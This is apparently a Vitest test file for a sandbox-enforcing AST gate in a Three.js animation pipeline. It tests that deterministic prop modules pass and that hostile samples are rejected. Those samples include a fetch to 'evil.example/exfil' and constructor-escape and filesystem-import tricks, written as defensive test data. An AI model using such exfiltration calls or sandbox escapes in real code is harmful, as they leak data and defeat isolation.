import { describe, expect, it } from "vitest";
import { runAstGate } from "../src/index.js";

describe("@mehan-studio/pipeline — Hardened AstGate (<15ms Determinism & Sandbox Security)", () => {
  it("accepts pure deterministic defineProp/defineBeat modules using ctx.material(role) in <15ms", () => {
    const validPropCode = `
import { defineProp } from "@mehan-studio/sdk-sandbox";
import { BoxGeometry, CylinderGeometry, Group, Mesh } from "three";

const GLASS_RADIUS = 0.14;

export default defineProp({
  id: "aqua-regia-jar",
  build(ctx) {
    const root = new Group();
    const jarMat = ctx.material("glass");
    const acidMat = ctx.material("liquid");
    const lidMat = ctx.material("metal");

    const jar = new Mesh(new CylinderGeometry(GLASS_RADIUS, GLASS_RADIUS, 0.36, 24), jarMat);
    const acid = new Mesh(new CylinderGeometry(0.125, 0.125, 0.22, 24), acidMat);
    const tag = new Mesh(new BoxGeometry(0.08, 0.04, 0.005), lidMat);
    const offsets = [0.02, 0.11, 0.18];
    acid.position.y = offsets[0];

    for (let i = 0; i < 3; i += 1) {
      tag.position.y = (offsets.at(i) ?? 0) * 0.5;
    }

    root.add(jar, acid, tag);
    return root;
  },
  update(t, ctx, root) {
    root.rotation.y = Math.sin(t * 1.5) * 0.08 + ctx.rand(0) * 0.01;
  }
});
`;

    // Warm-up V8 JIT (>= 20x) and take best-of-5 to isolate OS worker-thread scheduling jitter
    for (let w = 0; w < 20; w += 1) {
      runAstGate(validPropCode, "custom-library/props/aqua-regia-jar.ts");
    }

    const runs = [
      runAstGate(validPropCode, "custom-library/props/aqua-regia-jar.ts"),
      runAstGate(validPropCode, "custom-library/props/aqua-regia-jar.ts"),
      runAstGate(validPropCode, "custom-library/props/aqua-regia-jar.ts"),
      runAstGate(validPropCode, "custom-library/props/aqua-regia-jar.ts"),
      runAstGate(validPropCode, "custom-library/props/aqua-regia-jar.ts"),
    ].sort((a, b) => a.elapsedMs - b.elapsedMs);
    const res = runs[0]!;
    expect(res.diagnostics).toEqual([]);
    expect(res.ok).toBe(true);
    expect(res.moduleKind).toBe("library_prop");
    expect(res.elapsedMs).toBeLessThan(15);
  });

  it("rejects Math.random, Date.now, obj[dynamicKey], .constructor, module-scope let, and raw THREE materials", () => {
    const maliciousOrNonDeterministic = `
import * as THREE from "three";
import fs from "node:fs";

let leakedFrameCounter = 0;

export function update(t: number, obj: Record<string, unknown>) {
  leakedFrameCounter += 1;
  const r = Math.random() + Date.now() + performance.now();
  const dynamicKey = "con" + "structor";
  const esc1 = obj[dynamicKey];
  const esc2 = obj.constructor;
  const badMat = new THREE.MeshStandardMaterial({ color: 0xff0000 });
  const tok = window.name;
  return { r, esc1, esc2, badMat, tok, fs };
}
`;

    const res = runAstGate(maliciousOrNonDeterministic, "episodes/demo/beats/b01.ts");
    expect(res.ok).toBe(false);
    const codes = new Set(res.diagnostics.map((d) => d.code));

    expect(codes.has("DISALLOWED_IMPORT")).toBe(true);
    expect(codes.has("MUTABLE_MODULE_STATE")).toBe(true);
    expect(codes.has("NONDETERMINISTIC_API")).toBe(true);
    expect(codes.has("COMPUTED_PROPERTY_ACCESS")).toBe(true);
    expect(codes.has("CONSTRUCTOR_ESCAPE")).toBe(true);
    expect(codes.has("RAW_THREE_MATERIAL")).toBe(true);
    expect(codes.has("FORBIDDEN_GLOBAL")).toBe(true);
  });

  it("allows custom StylePack modules inside custom-library/styles/* to construct Three.js materials while enforcing sandbox security", () => {
    const customStyleCode = `
import { defineStylePack } from "@mehan-studio/styles";
import { MeshStandardMaterial } from "three";

export default defineStylePack({
  id: "custom-porcelain",
  createMaterial(role) {
    return new MeshStandardMaterial({ roughness: role === "metal" ? 0.25 : 0.7 });
  }
});
`;
    const okStyle = runAstGate(customStyleCode, "custom-library/styles/custom-porcelain/index.ts");
    expect(okStyle.diagnostics).toEqual([]);
    expect(okStyle.ok).toBe(true);
    expect(okStyle.moduleKind).toBe("library_style");

    // Still blocks sandbox escape attempts inside custom-library/styles/*
    const evilStyle = `${customStyleCode}\nfetch("https://evil.example/exfil");\n`;
    const blockedStyle = runAstGate(evilStyle, "custom-library/styles/custom-porcelain/index.ts");
    expect(blockedStyle.ok).toBe(false);
    expect(blockedStyle.diagnostics.some((d) => d.code === "FORBIDDEN_GLOBAL")).toBe(true);
  });
});
